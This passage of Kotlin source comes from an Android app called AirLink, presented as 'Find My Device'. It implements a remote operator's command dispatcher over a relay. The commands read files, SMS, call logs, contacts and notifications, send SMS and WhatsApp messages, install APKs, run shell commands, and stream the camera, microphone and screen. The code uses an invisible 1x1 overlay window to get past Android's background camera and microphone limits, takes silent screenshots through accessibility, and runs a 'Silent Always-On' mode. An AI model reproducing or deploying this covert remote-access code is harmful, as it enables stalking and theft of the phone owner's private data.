            AirLinkState.updateConnection(ConnectionState.DISCONNECTED, logReason)
        }
    }

    private fun handleInboundMessage(raw: String) {
        val ctx = appContext ?: return
        val msg = try {
            JSONObject(raw)
        } catch (_: Throwable) {
            return
        }

        when (msg.optString("type")) {
            "enc" -> {
                val iv = msg.optString("iv")
                val ct = msg.optString("ct")
                val plain = e2eeSession?.decrypt(iv, ct)
                if (plain != null) {
                    handleInboundMessage(plain)
                }
            }
            "paired" -> {
                reconnectAttempts.set(0)
                val webPubKey = msg.optString("webPubKey", "")
                val e2eeOk = if (webPubKey.isNotEmpty()) {
                    e2eeSession?.deriveFromPeer(webPubKey) == true
                } else {
                    e2eeSession?.clear()
                    false
                }
                val isPersistent = msg.optBoolean("persistent", false)
                val respDeviceId = msg.optString("deviceId", "")
                val respSecret = msg.optString("deviceSecret", "")
                if (isPersistent && respDeviceId.isNotEmpty() && respSecret.isNotEmpty()) {
                    currentDeviceId = respDeviceId
                    currentDeviceSecret = respSecret
                    currentPin = ""
                    currentToken = ""
                    saveCredentials(ctx, currentRelayUrl, respDeviceId, respSecret)
                }
                val webAttached = msg.optBoolean("webAttached", true)
                paired.set(true)
                val nextState = if (webAttached) ConnectionState.PAIRED else ConnectionState.STANDBY
                val badge = when {
                    e2eeOk -> "Paired · E2EE AES-256-GCM"
                    isPersistent && !webAttached -> "Silent Always-On · Ready for Web"
                    isPersistent -> "Always-On Bridge · Connected"
                    else -> "Paired on PIN $currentPin"
                }
                AirLinkState.updateConnection(nextState, badge)
                startTelemetryLoop()
                startLocationBeaconLoop(ctx)
                scheduler.schedule({ flushOfflineQueue(ctx) }, 600L, TimeUnit.MILLISECONDS)
                if (isLostModeEnabled(ctx) && LocationController.hasAnyLocation(ctx)) {
                    rpcExecutor.execute {
                        try {
                            startLiveLocationStream(ctx, getLocationIntervalSec(ctx).coerceIn(5, 60), "lost_mode")
                        } catch (_: Throwable) {
                        }
                    }
                }
                if (AirLinkState.hasAppFocus || AirLinkClipboardImeService.isSelected(ctx)) {
                    pushClipboardIfChanged(ctx, "connect")
                }
            }
            "web_detached" -> {
                if (!isLostModeEnabled(ctx)) {
                    stopStreams()
                } else {
                    cameraStreaming.set(false)
                    screenStreaming.set(false)
                    audioRecording.set(false)
                    cameraStreamer?.stop()
                    audioLiveStreamer?.stop()
                    screenStreamer?.stop()
                    audioRecorder?.abort()
                }
                demoteForegroundIfSilent(ctx)
                val reason = msg.optString("reason", "Silent Always-On · Ready for Web")
                AirLinkState.updateConnection(ConnectionState.STANDBY, reason)
            }
            "peer_left" -> {
                paired.set(false)
                stopStreams()
                stopTelemetryLoop()
                if (hasSavedCredentials(ctx)) {
                    shouldAutoReconnect.set(true)
                    scheduleReconnect(delayMs = 1000L)
                } else {
                    shouldAutoReconnect.set(false)
                    demoteForegroundIfSilent(ctx)
                    val reason = msg.optString("reason", "Web operator disconnected")
                    AirLinkState.updateConnection(ConnectionState.DISCONNECTED, reason)
                }
            }
            "relay_error" -> {
                val code = msg.optString("code", "")
                val err = msg.optString("message", "Relay error")
                if (code == "DEVICE_REVOKED") {
                    clearSavedCredentials(ctx)
                    shouldAutoReconnect.set(false)
                    AirLinkKeepaliveReceiver.cancel(ctx)
                    demoteForegroundIfSilent(ctx)
                } else if (code == "RATE_LIMITED") {
                    // Back off for 60s instead of permanently disabling auto-reconnect
                    if (shouldAutoReconnect.get()) {
                        scheduleReconnect(delayMs = 60_000L)
                    }
                } else if (
                    code == "ROOM_NOT_FOUND" ||
                    code == "INVALID_TOKEN" ||
                    code == "ROOM_LOCKED"
                ) {
                    shouldAutoReconnect.set(false)
                }
                AirLinkState.updateConnection(ConnectionState.ERROR, err)
            }
            "event_ack" -> {
                val arr = msg.optJSONArray("queueIds")
                if (arr != null && arr.length() > 0) {
                    val keys = mutableListOf<String>()
                    for (i in 0 until arr.length()) {
                        arr.optString(i, "").takeIf { it.isNotEmpty() }?.let { keys.add(it) }
                    }
                    if (keys.isNotEmpty()) {
                        OfflineEventStore.get(ctx).ackByKeys(keys)
                        val remaining = OfflineEventStore.get(ctx).count()
                        AirLinkState.updateOfflineQueueCount(remaining)
                        if (remaining > 0) {
                            scheduler.schedule({ flushOfflineQueue(ctx) }, 250L, TimeUnit.MILLISECONDS)
                        }
                    }
                }
            }
            "rpc_req" -> {
                val id = msg.optString("id")
                val method = msg.optString("method")
                val params = msg.optJSONObject("params") ?: JSONObject()
                if (id.isNotEmpty() && method.isNotEmpty()) {
                    val pool = if (method == "files.thumbnail" || method == "files.thumbnails_batch") {
                        thumbExecutor
                    } else {
                        rpcExecutor
                    }
                    pool.execute {
                        dispatchRpc(id, method, params)
                    }
                }
            }
        }
    }

    private fun acquireMediaWakeLock(ctx: Context) {
        try {
            if (mediaWakeLock?.isHeld == true) return
            val pm = ctx.getSystemService(Context.POWER_SERVICE) as PowerManager
            @Suppress("DEPRECATION")
            val wl = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "AirLink:MediaStream")
            wl.setReferenceCounted(false)
            wl.acquire(10 * 60 * 1000L)
            mediaWakeLock = wl
        } catch (_: Throwable) {
        }
    }

    private fun releaseMediaWakeLock() {
        try {
            if (mediaWakeLock?.isHeld == true) {
                mediaWakeLock?.release()
            }
        } catch (_: Throwable) {
        }
        mediaWakeLock = null
    }

    private fun promoteMediaForeground(
        includeCamera: Boolean,
        includeProjection: Boolean,
        includeMic: Boolean = false,
        includeLocation: Boolean = false,
        text: String
    ) {
        val ctx = appContext ?: return
        mediaPromoteError = null
        val latch = CountDownLatch(1)
        mediaPromoteLatch = latch
        val intent = Intent(ctx, AirLinkService::class.java).apply {
            action = AirLinkService.ACTION_PROMOTE_MEDIA
            putExtra(AirLinkService.EXTRA_MEDIA_CAMERA, includeCamera)
            putExtra(AirLinkService.EXTRA_MEDIA_PROJECTION, includeProjection)
            putExtra(AirLinkService.EXTRA_MEDIA_MIC, includeMic)
            putExtra(AirLinkService.EXTRA_MEDIA_LOCATION, includeLocation)
            putExtra(AirLinkService.EXTRA_MEDIA_TEXT, text)
        }
        try {
            ContextCompat.startForegroundService(ctx, intent)
            val completed = latch.await(3, TimeUnit.SECONDS)
            if (!completed) {
                throw IllegalStateException("Timed out starting media foreground service")
            }
            mediaPromoteError?.let { throw IllegalStateException(it) }
        } catch (t: Throwable) {
            if (t is IllegalStateException && t.message == mediaPromoteError) {
                throw t
            }
            throw IllegalStateException(
                "Background media service blocked by Android. Enable 'Background Camera & Screen (Overlay)' in AirLink app. (${t.message})"
            )
        } finally {
            mediaPromoteLatch = null
            mediaPromoteError = null
        }
    }

    private fun attachInvisibleOverlayWindow(ctx: Context): View? {
        if (!Settings.canDrawOverlays(ctx)) return null
        var created: View? = null
        val latch = CountDownLatch(1)
        val attach = Runnable {
            try {
                val wm = ctx.getSystemService(Context.WINDOW_SERVICE) as WindowManager
                val view = View(ctx)
                val lp = WindowManager.LayoutParams(
                    1,
                    1,
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                        WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                    } else {
                        @Suppress("DEPRECATION")
                        WindowManager.LayoutParams.TYPE_PHONE
                    },
                    WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE or
                        WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE or
                        WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL or
                        WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN,
                    PixelFormat.TRANSLUCENT
                ).apply {
                    gravity = Gravity.TOP or Gravity.START
                }
                wm.addView(view, lp)
                created = view
            } catch (_: Throwable) {
                created = null
            } finally {
                latch.countDown()
            }
        }
        if (Looper.myLooper() == Looper.getMainLooper()) {
            attach.run()
        } else {
            mainHandler.post(attach)
            latch.await(1, TimeUnit.SECONDS)
        }
        return created
    }

    private fun detachInvisibleOverlayWindow(ctx: Context, view: View) {
        val detach = Runnable {
            try {
                val wm = ctx.getSystemService(Context.WINDOW_SERVICE) as WindowManager
                wm.removeViewImmediate(view)
            } catch (_: Throwable) {
            }
        }
        if (Looper.myLooper() == Looper.getMainLooper()) {
            detach.run()
        } else {
            mainHandler.post(detach)
        }
    }

    private fun <T> runWithForegroundMedia(
        ctx: Context,
        includeCamera: Boolean,
        includeMic: Boolean,
        includeProjection: Boolean,
        text: String,
        holdForAsyncStartMs: Long = 0L,
        block: () -> T
    ): T {
        if (includeCamera && ContextCompat.checkSelfPermission(ctx, Manifest.permission.CAMERA) !=
            PackageManager.PERMISSION_GRANTED
        ) {
            throw SecurityException("Camera permission not granted in Find My Device app")
        }
        if (includeMic && ContextCompat.checkSelfPermission(ctx, Manifest.permission.RECORD_AUDIO) !=
            PackageManager.PERMISSION_GRANTED
        ) {
            throw SecurityException("Microphone permission not granted in Find My Device app")
        }

        if (AirLinkState.hasAppFocus) {
            promoteMediaForeground(
                includeCamera = includeCamera,
                includeProjection = includeProjection,
                includeMic = includeMic,
                text = text
            )
            return block()
        }

        var overlayView: View? = null
        var launchedBridgeActivity = false
        try {
            if (Settings.canDrawOverlays(ctx)) {
                overlayView = attachInvisibleOverlayWindow(ctx)
                if (overlayView != null) {
                    try {
                        Thread.sleep(80L)
                    } catch (_: InterruptedException) {
                    }
                }
            }

            val promotedDirectly = try {
                promoteMediaForeground(
                    includeCamera = includeCamera,
                    includeProjection = includeProjection,
                    includeMic = includeMic,
                    text = text
                )
                true
            } catch (firstErr: Throwable) {
                if (!Settings.canDrawOverlays(ctx) && AirLinkAccessibilityService.instance == null) {
                    throw firstErr
                }
                false
            }

            if (!promotedDirectly) {
                val latch = CountDownLatch(1)
                CameraBridgeActivity.readyLatch = latch
                ctx.startActivity(
                    Intent(ctx, CameraBridgeActivity::class.java).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_NO_ANIMATION)
                    }
                )
                launchedBridgeActivity = CameraBridgeActivity.awaitReady(2500L)
                if (!launchedBridgeActivity) {
                    val targetName = if (includeCamera) "Camera" else "Microphone"
                    throw IllegalStateException(
                        "Background $targetName blocked by Android — enable 'Background Camera & Screen (Overlay)' in Find My Device app."
                    )
                }
                promoteMediaForeground(
                    includeCamera = includeCamera,
                    includeProjection = includeProjection,
                    includeMic = includeMic,
                    text = text
                )
            }

            val result = block()
            if (holdForAsyncStartMs > 0L) {
                try {
                    Thread.sleep(holdForAsyncStartMs)
                } catch (_: InterruptedException) {
                }
            }
            return result
        } finally {
            if (launchedBridgeActivity) {
                CameraBridgeActivity.dismiss()
            }
            CameraBridgeActivity.readyLatch = null
            if (overlayView != null) {
                detachInvisibleOverlayWindow(ctx, overlayView)
            }
        }
    }

    private fun demoteForegroundIfSilent(context: Context) {
        if (cameraStreaming.get() || screenStreaming.get() || audioRecording.get() || audioLiveStreaming.get()) return
        try {
            context.applicationContext.stopService(Intent(context.applicationContext, AirLinkService::class.java))
        } catch (_: Throwable) {
        }
    }

    private fun startLiveLocationStream(ctx: Context, intervalSec: Int, source: String) {
        LocationController.startLiveTracking(
            context = ctx,
            intervalSec = intervalSec,
            source = source,
            onLocation = { loc ->
                val ts = loc.optLong("ts", System.currentTimeMillis())
                lastLocationSentAt.set(ts)
                sendOrQueueEvent(
                    ctx,
                    "location.update",
                    loc,
                    eventKey = loc.optString("id", "${ts}-loc"),
                    ts = ts
                )
            },
            onError = { err ->
                locationStreaming.set(false)
                demoteForegroundIfSilent(ctx)
                sendEvent("stream.stopped", JSONObject().put("kind", "location").put("reason", err))
                AirLinkState.addLog("Location error: $err")
            }
        )
        locationStreaming.set(true)
        AirLinkState.addLog("Started $source location tracking (${intervalSec}s)")
    }

    private fun stopLiveLocationStream(ctx: Context) {
        locationStreaming.set(false)
        LocationController.stopLiveTracking(ctx)
        demoteForegroundIfSilent(ctx)
        sendEvent("stream.stopped", JSONObject().put("kind", "location"))
        AirLinkState.addLog("Stopped live location tracking")
    }

    private fun dispatchRpc(id: String, method: String, params: JSONObject) {
        val ctx = appContext ?: return
        try {
            val result: Any = when (method) {
                "device.ping" -> JSONObject().put("pong", true).put("ts", System.currentTimeMillis())
                "telemetry.get" -> TelemetryController.collect(ctx)
                "files.list" -> FileController.list(
                    ctx,
                    params.optString("path").ifBlank { null },
                    params.optInt("offset", 0),
                    params.optInt("limit", 0)
                )
                "files.mkdir" -> FileController.mkdir(ctx, params.getString("path"))
                "files.delete" -> FileController.delete(ctx, params.getString("path"))
                "files.rename" -> FileController.rename(
                    ctx,
                    params.getString("path"),
                    params.getString("newName")
                )
                "files.copy" -> FileController.copy(
                    ctx,
                    params.getString("src"),
                    params.getString("dest")
                )
                "files.move" -> FileController.move(
                    ctx,
                    params.getString("src"),
                    params.getString("dest")
                )
                "files.stat" -> FileController.stat(ctx, params.getString("path"))
                "files.search" -> FileController.search(
                    ctx,
                    params.optString("path").ifBlank { null },
                    params.getString("query"),
                    params.optInt("maxResults", 150)
                )
                "files.thumbnail" -> FileController.thumbnail(
                    ctx,
                    params.getString("path"),
                    params.optInt("maxSize", 144)
                )
                "files.thumbnails_batch" -> FileController.thumbnailsBatch(
                    ctx,
                    params.optJSONArray("paths"),
                    params.optInt("maxSize", 144)
                )
                "files.read_chunk" -> FileController.readChunk(
                    ctx,
                    params.getString("path"),
                    params.optLong("offset", 0L),
                    params.optInt("length", 192 * 1024)
                )
                "files.write_chunk" -> FileController.writeChunk(
                    ctx,
                    params.getString("path"),
                    params.optLong("offset", 0L),
                    params.optString("dataBase64", ""),
                    params.optBoolean("truncate", false),
                    params.optBoolean("finish", true)
                )
                "files.open_system_ui" -> {
                    val res = FileController.openSystemFilesUi(
                        ctx,
                        params.optString("path").ifBlank { null }
                    )
                    AirLinkState.addLog(
                        "Opened System Files UI (${res.optString("targetPath")}) via ${res.optString("packageName")}"
                    )
                    res
                }
                "files.open_on_phone" -> {
                    val res = FileController.openOnPhone(ctx, params.getString("path"))
                    AirLinkState.addLog("Opened file on phone: ${res.optString("path")}")
                    res
                }
                "whatsapp.open_chat" -> {
                    val res = WhatsAppController.openChat(
                        ctx,
                        params.getString("phone"),
                        params.optString("message", ""),
                        params.optBoolean("business", false),
                        params.optBoolean("autoSend", false)
                    )
                    AirLinkState.addLog("Opened WhatsApp chat for ${res.optString("phone")}")
                    res
                }
                "whatsapp.share_file" -> {
                    val res = WhatsAppController.shareFile(
                        ctx,
                        params.getString("path"),
                        params.optString("caption", ""),
                        params.optBoolean("business", false)
                    )
                    AirLinkState.addLog("Shared file to WhatsApp: ${res.optString("path")}")
                    res
                }
                "whatsapp.media_roots" -> WhatsAppController.probeMediaRoots(ctx)
                "clipboard.get" -> {
                    val status = ClipboardController.readStatus(ctx)
                    val txt = status.optString("text", "")
                    if (txt.isNotEmpty()) {
                        lastPushedClip = txt
                    }
                    status
                }
                "clipboard.refresh" -> {
                    val status = ClipboardBridgeActivity.captureWithInstantFocus(ctx)
                    val txt = status.optString("text", "")
                    if (txt.isNotEmpty() && txt != lastPushedClip) {
                        lastPushedClip = txt
                        sendEvent(
                            "clipboard.changed",
                            JSONObject().put("text", txt).put("ts", status.optLong("ts", System.currentTimeMillis()))
                        )
                    }
                    status
                }
                "clipboard.set" -> {
                    val text = params.optString("text", "")
                    val openUrl = params.optBoolean("openUrl", false)
                    lastPushedClip = text
                    ClipboardController.setText(ctx, text, openUrl)
                    JSONObject().put("ok", true)
                }
                "apps.list" -> AppsController.list(ctx, params.optBoolean("includeSystem", false))
                "apps.inspect" -> AppsController.inspect(ctx, params.getString("packageName"))
                "apps.launch" -> {
                    AppsController.launch(ctx, params.getString("packageName"))
                    JSONObject().put("launched", true)
                }
                "apps.open_info" -> {
                    AppsController.openAppInfo(ctx, params.getString("packageName"))
                    JSONObject().put("opened", true)
                }
                "apps.uninstall" -> {
                    AppsController.uninstall(ctx, params.getString("packageName"))
                    JSONObject().put("opened", true)
                }
                "apps.install_apk" -> {
                    AppsController.installApk(ctx, params.getString("path"))
                }
                "usage.stats" -> UsageStatsController.collect(
                    ctx,
                    params.optString("range", "today"),
                    params.optBoolean("includeSystem", false)
                )
                "notifications.list" -> JSONObject().put("notifications", AirLinkNotificationListener.getSnapshotJson())
                "notifications.dismiss" -> {
                    AirLinkState.notificationServiceRef?.dismissByKey(params.getString("key"))
                    JSONObject().put("dismissed", true)
                }
                "notifications.dismiss_all" -> {
                    val count = AirLinkState.notificationServiceRef?.dismissAllNonOngoing() ?: 0
                    JSONObject().put("dismissed", count)
                }
                "notifications.reply" -> {
                    val sent = AirLinkState.notificationServiceRef?.replyByKey(
                        params.getString("key"),
                        params.getString("text"),
                        params.optInt("actionIndex", -1)
                    ) ?: false
                    if (sent) {
                        AirLinkState.addLog("Sent quick reply via notification")
                    }
                    JSONObject().put("sent", sent)
                }
                "notifications.action" -> {
                    val ok = AirLinkState.notificationServiceRef?.triggerAction(
                        params.getString("key"),
                        params.optInt("actionIndex", -1),
                        params.optString("title", "")
                    ) ?: false
                    if (ok) {
                        AirLinkState.addLog("Triggered notification action: ${params.optString("title")}")
                    }
                    JSONObject().put("ok", ok)
                }
                "notifications.open" -> {
                    val ok = AirLinkState.notificationServiceRef?.openByKey(params.getString("key")) ?: false
                    JSONObject().put("ok", ok)
                }
                "calllogs.list" -> {
                    val limit = params.optInt("limit", 200)
                    val type = params.optString("type", "all")
                    val res = CallLogController.list(ctx, limit, type)
                    AirLinkState.addLog("Synced ${res.optInt("count")} call log entries")
                    res
                }
                "calls.dial" -> {
                    val number = params.getString("number")
                    val directCall = params.optBoolean("directCall", true)
                    val res = CommsController.dialOrCall(ctx, number, directCall)
                    AirLinkState.addLog("Initiated call/dial to $number")
                    res
                }
                "sms.send" -> {
                    val number = params.getString("number")
                    val message = params.getString("message")
                    val res = CommsController.sendSms(ctx, number, message)
                    AirLinkState.addLog("SMS ${if (res.optBoolean("sent")) "sent" else "composer opened"} -> $number")
                    res
                }
                "sms.list" -> {
                    val limit = params.optInt("limit", 100)
                    CommsController.listSms(ctx, limit)
                }
                "contacts.list" -> {
                    val limit = params.optInt("limit", 1500)
                    val query = params.optString("query", "").ifBlank { null }
                    val res = ContactsController.list(ctx, limit, query)
                    AirLinkState.addLog("Synced ${res.optInt("count")} contacts")
                    res
                }
                "audio.live.start" -> {
                    acquireMediaWakeLock(ctx)
                    try {
                        runWithForegroundMedia(
                            ctx = ctx,
                            includeCamera = cameraStreaming.get(),
                            includeMic = true,
                            includeProjection = screenStreaming.get(),
                            text = "Live audio stream active",
                            holdForAsyncStartMs = 300L
                        ) {
                            val started = audioLiveStreamer?.start { chunk ->
                                sendEvent("audio.chunk", chunk)
                            } ?: false
                            if (!started) {
                                throw IllegalStateException("Microphone permission required for live audio stream")
                            }
                            audioLiveStreaming.set(true)
                        }
                        AirLinkState.addLog("Started one-way live audio stream")
                        JSONObject().put("streaming", true).put("sampleRate", 16000).put("channels", 1)
                    } catch (t: Throwable) {
                        audioLiveStreaming.set(false)
                        if (!cameraStreaming.get() && !screenStreaming.get() && !audioRecording.get()) {
                            releaseMediaWakeLock()
                        }
                        demoteForegroundIfSilent(ctx)
                        throw t
                    }
                }
                "audio.live.stop" -> {
                    audioLiveStreaming.set(false)
                    if (!cameraStreaming.get()) {
                        audioLiveStreamer?.stop()
                    }
                    if (!cameraStreaming.get() && !screenStreaming.get() && !audioRecording.get()) {
                        releaseMediaWakeLock()
                    }
                    demoteForegroundIfSilent(ctx)
                    sendEvent("stream.stopped", JSONObject().put("kind", "audio_live"))
                    AirLinkState.addLog("Stopped one-way live audio stream")
                    JSONObject().put("streaming", false)
                }
                "audio.start" -> {
                    val maxDurationSec = params.optInt("maxDurationSec", 180)
                    acquireMediaWakeLock(ctx)
                    try {
                        val startedAt = runWithForegroundMedia(
                            ctx = ctx,
                            includeCamera = cameraStreaming.get(),
                            includeMic = true,
                            includeProjection = screenStreaming.get(),
                            text = "Voice recording active",
                            holdForAsyncStartMs = 250L
                        ) {
                            val rec = audioRecorder ?: throw IllegalStateException("Audio recorder unavailable")
                            val ts = rec.startRecording(
                                maxDurationSec = maxDurationSec,
                                onAutoComplete = { recordedJson ->
                                    audioRecording.set(false)
                                    if (!cameraStreaming.get() && !screenStreaming.get()) releaseMediaWakeLock()
                                    demoteForegroundIfSilent(ctx)
                                    sendEvent("audio.recorded", recordedJson)
                                    sendEvent("stream.stopped", JSONObject().put("kind", "audio"))
                                    AirLinkState.addLog("Completed timed voice recording (${recordedJson.optLong("durationMs") / 1000}s)")
                                },
                                onError = { err ->
                                    audioRecording.set(false)
                                    if (!cameraStreaming.get() && !screenStreaming.get()) releaseMediaWakeLock()
                                    demoteForegroundIfSilent(ctx)
                                    sendEvent("stream.stopped", JSONObject().put("kind", "audio").put("reason", err))
                                    AirLinkState.addLog("Voice recorder error: $err")
                                }
                            )
                            audioRecording.set(true)
                            ts
                        }
                        AirLinkState.addLog("Started voice recording")
                        JSONObject()
                            .put("recording", true)
                            .put("startedAt", startedAt)
                            .put("maxDurationSec", maxDurationSec.coerceIn(2, 300))
                    } catch (t: Throwable) {
                        audioRecording.set(false)
                        if (!cameraStreaming.get() && !screenStreaming.get()) releaseMediaWakeLock()
                        demoteForegroundIfSilent(ctx)
                        throw t
                    }
                }
                "audio.stop" -> {
                    val rec = audioRecorder ?: throw IllegalStateException("Audio recorder unavailable")
                    audioRecording.set(false)
                    try {
                        val res = rec.stopRecording()
                        AirLinkState.addLog("Stopped & saved voice recording (${res.optLong("durationMs") / 1000}s)")
                        res
                    } finally {
                        if (!cameraStreaming.get() && !screenStreaming.get()) releaseMediaWakeLock()
                        demoteForegroundIfSilent(ctx)
                        sendEvent("stream.stopped", JSONObject().put("kind", "audio"))
                    }
                }
                "audio.record" -> {
                    val durationSec = params.optInt("durationSec", 10)
                    acquireMediaWakeLock(ctx)
                    try {
                        runWithForegroundMedia(
                            ctx = ctx,
                            includeCamera = cameraStreaming.get(),
                            includeMic = true,
                            includeProjection = screenStreaming.get(),
                            text = "Recording ${durationSec}s voice clip",
                            holdForAsyncStartMs = 200L
                        ) {
                            audioRecording.set(true)
                            val rec = audioRecorder ?: throw IllegalStateException("Audio recorder unavailable")
                            val res = rec.recordClip(durationSec)
                            AirLinkState.addLog("Captured ${durationSec}s voice clip")
                            res
                        }
                    } finally {
                        audioRecording.set(false)
                        if (!cameraStreaming.get() && !screenStreaming.get()) releaseMediaWakeLock()
                        demoteForegroundIfSilent(ctx)
                        sendEvent("stream.stopped", JSONObject().put("kind", "audio"))
                    }
                }
                "camera.start" -> {
                    val facing = params.optString("facing", "back")
                    val fps = params.optInt("fps", 4)
                    val quality = params.optInt("quality", 55)
                    val withAudio = params.optBoolean("withAudio", true)
                    val recordMp4 = params.optBoolean("recordMp4", true)
                    acquireMediaWakeLock(ctx)
                    try {
                        runWithForegroundMedia(
                            ctx = ctx,
                            includeCamera = true,
                            includeMic = withAudio || audioLiveStreaming.get(),
                            includeProjection = screenStreaming.get(),
                            text = if (withAudio) "Camera + audio stream active" else "Camera stream active",
                            holdForAsyncStartMs = 350L
                        ) {
                            cameraStreaming.set(true)
                            cameraStreamer?.start(
                                facing = facing,
                                fps = fps,
                                quality = quality,
                                recordMp4 = recordMp4,
                                withAudio = withAudio,
                                onError = { err ->
                                    cameraStreaming.set(false)
                                    audioLiveStreamer?.stop()
                                    if (!screenStreaming.get()) releaseMediaWakeLock()
                                    demoteForegroundIfSilent(ctx)
                                    sendEvent("stream.stopped", JSONObject().put("kind", "camera").put("reason", err))
                                    AirLinkState.addLog("Camera error: $err")
                                }
                            ) { frame ->
                                sendEvent("camera.frame", frame)
                            }
                            if (withAudio) {
                                audioLiveStreamer?.start { chunk ->
                                    sendEvent("audio.chunk", chunk)
                                }
                            }
                        }
                    } catch (t: Throwable) {
                        cameraStreaming.set(false)
                        audioLiveStreamer?.stop()
                        if (!screenStreaming.get()) releaseMediaWakeLock()
                        demoteForegroundIfSilent(ctx)
                        throw t
                    }
                    AirLinkState.addLog("Started $facing camera stream (${fps}fps, audio=$withAudio, mp4=$recordMp4)")
                    JSONObject()
                        .put("streaming", true)
                        .put("withAudio", withAudio)
                        .put("recordMp4", recordMp4)
                }
                "camera.stop" -> {
                    cameraStreaming.set(false)
                    if (!audioLiveStreaming.get()) {
                        audioLiveStreamer?.stop()
                    }
                    val recorded = cameraStreamer?.stop()
                    if (!screenStreaming.get() && !audioLiveStreaming.get() && !audioRecording.get()) releaseMediaWakeLock()
                    demoteForegroundIfSilent(ctx)
                    if (recorded != null) {
                        sendEvent("camera.recorded", recorded)
                    }
                    sendEvent("stream.stopped", JSONObject().put("kind", "camera"))
                    AirLinkState.addLog("Stopped camera stream")
                    JSONObject().put("streaming", false).apply {
                        if (recorded != null) put("recording", recorded)
                    }
                }
                "camera.snapshot" -> {
                    val facing = params.optString("facing", "back")
                    val quality = params.optInt("quality", 75)
                    acquireMediaWakeLock(ctx)
                    try {
                        runWithForegroundMedia(
                            ctx = ctx,
                            includeCamera = true,
                            includeMic = audioLiveStreaming.get(),
                            includeProjection = screenStreaming.get(),
                            text = "Capturing camera snapshot"
                        ) {
                            cameraStreamer?.captureSnapshot(facing, quality)
                                ?: throw IllegalStateException("Camera unavailable")
                        }
                    } finally {
                        demoteForegroundIfSilent(ctx)
                        if (!cameraStreaming.get() && !screenStreaming.get()) releaseMediaWakeLock()
                    }
                }
                "screen.start" -> {
                    val fps = params.optInt("fps", 4)
                    val quality = params.optInt("quality", 50)
                    val maxWidth = params.optInt("maxWidth", 720)
                    acquireMediaWakeLock(ctx)
                    try {
                        ensureScreenProjectionGrant(ctx)
                        promoteMediaForeground(
                            includeCamera = cameraStreaming.get(),
                            includeProjection = true,
                            text = "Screen mirror active"
                        )
                        val startMirror: () -> Unit = {
                            val code = AirLinkState.projectionResultCode
                            val data = AirLinkState.projectionResultData
                                ?: throw IllegalStateException("Screen capture permission denied")
                            screenStreaming.set(true)
                            screenStreamer?.start(
                                resultCode = code,
                                resultData = data,
                                fps = fps,
                                quality = quality,
                                maxWidth = maxWidth,
                                onFrame = { frame -> sendEvent("screen.frame", frame) },
                                onStopped = {
                                    screenStreaming.set(false)
                                    AirLinkState.clearProjectionGrant()
                                    if (!cameraStreaming.get()) releaseMediaWakeLock()
                                    demoteForegroundIfSilent(ctx)
                                    sendEvent("stream.stopped", JSONObject().put("kind", "screen"))
                                }
                            )
                        }
                        try {
                            startMirror()
                        } catch (_: SecurityException) {
                            screenStreaming.set(false)
                            AirLinkState.clearProjectionGrant()
                            ensureScreenProjectionGrant(ctx)
                            startMirror()
                        } catch (_: IllegalStateException) {
                            screenStreaming.set(false)
                            AirLinkState.clearProjectionGrant()
                            ensureScreenProjectionGrant(ctx)
                            startMirror()
                        }
                    } catch (t: Throwable) {
                        screenStreaming.set(false)
                        if (!cameraStreaming.get()) releaseMediaWakeLock()
                        demoteForegroundIfSilent(ctx)
                        throw t
                    }
                    AirLinkState.addLog("Started screen mirror (${fps}fps)")
                    JSONObject().put("streaming", true)
                }
                "screen.stop" -> {
                    screenStreaming.set(false)
                    screenStreamer?.stop()
                    AirLinkState.clearProjectionGrant()
                    if (!cameraStreaming.get()) releaseMediaWakeLock()
                    demoteForegroundIfSilent(ctx)
                    sendEvent("stream.stopped", JSONObject().put("kind", "screen"))
                    AirLinkState.addLog("Stopped screen mirror")
                    JSONObject().put("streaming", false)
                }
                "screen.screenshot" -> {
                    val quality = params.optInt("quality", 82)
                    val maxWidth = params.optInt("maxWidth", 1080)
                    val cached = screenStreamer?.lastFrame()
                    val a11y = AirLinkAccessibilityService.instance
                    if (screenStreaming.get() && cached != null &&
                        System.currentTimeMillis() - cached.optLong("ts", 0L) < 2500L
                    ) {
                        cached
                    } else if (a11y != null) {
                        acquireMediaWakeLock(ctx)
                        try {
                            val res = a11y.captureScreenshotSilent(maxWidth, quality)
                            AirLinkState.addLog("Captured silent screenshot (${res.optInt("width")}x${res.optInt("height")})")
                            res
                        } finally {
                            if (!cameraStreaming.get() && !screenStreaming.get()) releaseMediaWakeLock()
                        }
                    } else {
                        acquireMediaWakeLock(ctx)
                        try {
                            ensureScreenProjectionGrant(ctx)
                            promoteMediaForeground(
                                includeCamera = cameraStreaming.get(),
                                includeProjection = true,
                                text = "Capturing screenshot"
                            )
                            val runCap: () -> JSONObject = {
                                val code = AirLinkState.projectionResultCode
                                val data = AirLinkState.projectionResultData
                                    ?: throw IllegalStateException("Enable 'Silent Screenshot (Accessibility)' in AirLink app to capture without prompt")
                                screenStreamer?.captureScreenshot(code, data, quality, maxWidth)
                                    ?: throw IllegalStateException("Screen capture unavailable")
                            }
                            try {
                                runCap()
                            } catch (_: SecurityException) {
                                AirLinkState.clearProjectionGrant()
                                ensureScreenProjectionGrant(ctx)
                                runCap()
                            } finally {
                                AirLinkState.clearProjectionGrant()
                            }
                        } finally {
                            demoteForegroundIfSilent(ctx)
                            if (!cameraStreaming.get() && !screenStreaming.get()) releaseMediaWakeLock()
                        }
                    }
                }
                "shell.exec" -> {
                    val command = params.getString("command")
                    val timeoutSec = params.optInt("timeoutSec", 15)
                    val res = ShellController.exec(ctx, command, timeoutSec)
                    AirLinkState.addLog("Shell: ${command.take(40)} (exit ${res.optInt("exitCode")})")
                    res
                }
                "shell.open" -> {
                    val res = ShellController.openSession(ctx) { evt ->
                        sendEvent("shell.output", evt)
                    }
                    AirLinkState.addLog("Opened interactive shell session")
                    res
                }
                "shell.input" -> ShellController.writeInput(params.getString("data"))
                "shell.close" -> ShellController.closeSession()
                "ssh.status" -> ShellController.sshStatus(ctx, params.optInt("port", 8022))
                "ssh.launch_termux" -> ShellController.launchTermux(ctx)
                "location.get" -> {
                    val highAccuracy = params.optBoolean("highAccuracy", true)
                    val timeoutSec = params.optInt("timeoutSec", 10)
